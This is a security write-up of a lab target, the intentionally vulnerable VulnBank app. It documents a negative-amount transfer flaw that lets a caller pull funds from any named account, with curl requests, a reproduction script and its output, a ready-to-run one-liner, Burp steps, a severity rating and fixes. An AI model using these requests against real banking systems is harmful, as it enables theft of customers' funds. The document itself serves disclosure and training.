# Day 07 — Business Logic: Negative-Amount Transfer

**Target:** `https://vulnbank.org` (hosted Commando-X/vuln-bank)
**Date:** 2026-12-12
**Class:** Business Logic Flaw — OWASP **API6:2019 (Mass Assignment / Logic)** ·
closest CWE: **CWE-840 (Business Logic Errors)**, **CWE-20 (Improper Input Validation)**
**Tracker items:** #7 (negative / unvalidated transfer amounts)

---

## Summary

The `/transfer` endpoint moves `amount` from the caller's account to a named
`to_account`. It never checks that `amount` is **positive**. Sending a
**negative** amount reverses the direction of the money: the caller's balance
goes **up** and the account named as the recipient goes **down**.

Because you choose the `to_account`, this is a money-**pull** primitive — you can
siphon funds out of any account number you name, up to that account's balance.

I confirmed this between two accounts I created myself, and compared it against a
normal positive transfer so the reversal is unambiguous.

---

## Why this matters (plain terms)

A bank transfer has an obvious invariant: the amount must be greater than zero,
and money leaves the sender. VulnBank only ever does the arithmetic
(`sender = sender - amount`, `recipient = recipient + amount`) without first
checking the sign. Plug in a negative number and the subtraction becomes an
addition — the sender is now the one getting paid, by whichever account they
pointed at. The feature meant to *send* money can be run backwards to *take* it.

---

## Finding A — Negative amount reverses the transfer (item #7)

Two accounts, both mine, each starting at $1000.

```bash
# baseline: a normal +100 transfer. Sender loses, as expected.
curl -s -X POST https://vulnbank.org/transfer -H "Authorization: Bearer <sender_jwt>" \
  -H 'Content-Type: application/json' \
  -d '{"to_account":"8812993355","amount":100}'
# sender 1000 -> 900,  other 1000 -> 1100     (correct direction)

# the bug: a NEGATIVE transfer "to" the other account.
curl -s -X POST https://vulnbank.org/transfer -H "Authorization: Bearer <sender_jwt>" \
  -H 'Content-Type: application/json' \
  -d '{"to_account":"8812993355","amount":-500}'
# {"message":"Transfer Completed","new_balance":1400.0,"status":"success"}
# sender 900 -> 1400,  other 1100 -> 600       (money flowed the WRONG way)
```

The sender gained $500 and the account they named lost $500 — from a request that
the API reports as a successful, ordinary transfer.

## Finding B — The overdraft check protects the wrong party

The amount **is** validated against a balance — just the wrong one. A positive
transfer larger than the sender's balance is correctly rejected
(`"Insufficient funds"`). But with a negative amount the party being debited is
the `to_account`, so the check runs against the *victim's* balance:

```bash
# pull more than the target account holds -> blocked, because the check now
# guards the victim, not the attacker
curl ... -d '{"to_account":"8812993355","amount":-999999}'
# {"message":"Insufficient funds","status":"error"}
```

So the practical limit on a single pull is the target account's current balance.
An attacker can drain an account down toward zero, just not overdraw it. The
"insufficient funds" guard exists, but the missing sign check lets the attacker
decide who it applies to.

## Other input-validation observations

Quick checks on the same endpoint, all between my own accounts:

| Input | Result | Note |
|---|---|---|
| `amount: 0` | accepted, no-op | no minimum-amount check |
| `amount: 0.1` | accepted (`1399.9` / `600.1`) | float money → precision drift; currency should be integer minor-units |
| self-transfer (`to_account` == own) | accepted, net-zero | debit-then-credit same row; response briefly reports the mid-debit balance |
| `amount: "abc"` | `could not convert string to float: 'abc'` | verbose server-side exception leaked to the client (minor info disclosure) |

None of these move money on their own, but they confirm the amount is taken
straight into `float()` with no bounds or type guard — the same missing
validation that makes Finding A possible.

---

## Reproduce with the script

[`scripts/transfer_logic.py`](scripts/transfer_logic.py) opens two accounts, runs
a normal transfer, then the negative one, and reads balances back from the server
at each step:

```bash
python3 scripts/transfer_logic.py --base https://vulnbank.org
```
```
[1] opening two accounts (both yours), $1000 each
    start                      sender=1000.0  other=1000.0

[2] normal transfer: +100 sender -> other (expected: sender loses)
    after +100                 sender=900.0  other=1100.0

[3] negative transfer: -500 'to' other (the bug)
    after -500                 sender=1400.0  other=600.0

[4] overdraft check still runs - on the WRONG account:
    pulling more than the other account holds -> Insufficient funds

RESULT: VULNERABLE - a negative amount reverses the transfer, so the sender can
pull funds from any account number.
```

### One-liner (no clone)

```bash
B=https://vulnbank.org; PW='Testpass123!'; S="bl_$(openssl rand -hex 3)"; V="bl_$(openssl rand -hex 3)"; SV=$(curl -s -X POST $B/register -H 'Content-Type: application/json' -d "{\"username\":\"$V\",\"password\":\"$PW\",\"balance\":1000}"|python3 -c "import sys,json;print(json.load(sys.stdin)['debug_data']['account_number'])"); curl -s -X POST $B/register -H 'Content-Type: application/json' -d "{\"username\":\"$S\",\"password\":\"$PW\",\"balance\":1000}">/dev/null; TK=$(curl -s -X POST $B/login -H 'Content-Type: application/json' -d "{\"username\":\"$S\",\"password\":\"$PW\"}"|python3 -c "import sys,json;print(json.load(sys.stdin)['token'])"); echo "sender starts at 1000. sending a -500 transfer 'to' the other account:"; curl -s -X POST $B/transfer -H "Authorization: Bearer $TK" -H 'Content-Type: application/json' -d "{\"to_account\":\"$SV\",\"amount\":-500}"
```
The `new_balance` in the response is **1500** — the sender *gained* $500 from a
"transfer," proving the direction reversal on an account you just created.

---

## Reproduce in Burp Suite

1. **Make a normal transfer** between two accounts you own, and capture
   `POST /transfer` in **Proxy → HTTP history**.
2. **Send to Repeater.**
3. **Flip the sign.** Change the amount in the JSON body to a negative value:
   ```json
   {"to_account":"<other account>","amount":-500}
   ```
   *Send* → `{"message":"Transfer Completed","status":"success"}`.
4. **Read both balances back** (`GET /api/v3/user/<id>` for each): your account is
   **up** 500, the account you named is **down** 500 — the transfer ran backwards.

> ROE: name only a second account you own as `to_account`. A negative transfer
> "to" someone else's account number pulls *their* money — exactly the action
> reserved for a local instance.

## Impact & severity

| | |
|---|---|
| **Confidentiality** | None — no data is read |
| **Integrity** | High — move money out of arbitrary accounts; alter the ledger |
| **Availability** | None |
| **Privilege needed** | Low — any logged-in customer |

**CVSS 3.1:** `AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N` → **6.5 (Medium)**

The CVSS base lands at Medium, but the **business impact is severe**: this is
direct, unauthorized theft of funds from any account the attacker can name,
needing only a normal customer login. In a real bank this would be treated as
High/Critical regardless of the base score.

---

## Fix

- Validate `amount` server-side: require a number, require `amount > 0`, and
  reject anything else **before** touching balances.
- Store money as integer minor units (cents), not floats, to kill precision
  drift.
- Keep the "insufficient funds" check bound to the *sender*, evaluated after the
  sign check — never let input decide which account is debited.
- Return a generic error for bad input; don't echo Python exception strings.

---

## Notes / ROE

- Both accounts here were registered by me on the shared host; the only money
  moved was between my own two test accounts. I did **not** name, probe, or pull
  from any account I don't own, even though the bug would allow it — draining a
  real user's balance is exactly the destructive action the ROE reserves for a
  local instance.
- Race-condition variants of this endpoint (parallel transfers to double-spend)
  are noted but deferred to a local instance, since they are noisy and can leave
  balances inconsistent.
